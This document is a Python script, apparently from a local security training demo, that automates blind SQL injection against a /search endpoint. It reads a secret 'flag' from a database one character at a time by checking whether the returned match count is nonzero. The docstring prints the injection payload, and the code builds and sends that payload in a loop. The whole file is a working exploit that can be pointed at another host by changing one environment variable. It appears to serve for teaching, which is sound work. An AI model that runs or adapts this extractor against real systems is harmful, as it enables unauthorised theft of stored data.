#!/usr/bin/env python3
"""Blind SQL injection extractor for demo 05.

The /search endpoint only returns a count. The payload below turns every
request into a yes/no question about one character of the secret:

    ' AND (SELECT substr(value,1,1) FROM secrets WHERE name='flag')='f' -- 

Run it while the demo is up:

    make up
    make blind-extract
"""
import os
import re
import string
import sys
import urllib.parse
import urllib.request

BASE = os.environ.get("BASE", "http://127.0.0.1:8085")
CHARSET = string.ascii_letters + string.digits + "{}_-!@#$%^&*()"
MAX_LEN = 80


def oracle(payload):
    url = f"{BASE}/search?" + urllib.parse.urlencode({"q": payload})
    with urllib.request.urlopen(url, timeout=5) as response:
        body = response.read().decode("utf-8", "replace")
    match = re.search(r"Found (\d+) match", body)
    return bool(match and int(match.group(1)) > 0)


def test_char(position, char):
    payload = (
        "' AND (SELECT substr(value,{pos},1) FROM secrets "
        "WHERE name='flag')='{char}' -- "
    ).format(pos=position, char=char)
    return oracle(payload)


def main():
    secret = ""
    for position in range(1, MAX_LEN + 1):
        for char in CHARSET:
            if test_char(position, char):
                secret += char
                print(f"[+] {position:2d}: {char}  ({secret})", flush=True)
                break
        else:
            print("\n[!] no character matched; stopping", flush=True)
            break
        if secret.endswith("}"):
            break

    if secret:
        print(f"\n[+] extracted: {secret}")
    else:
        print("[!] nothing extracted — is the demo running?")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
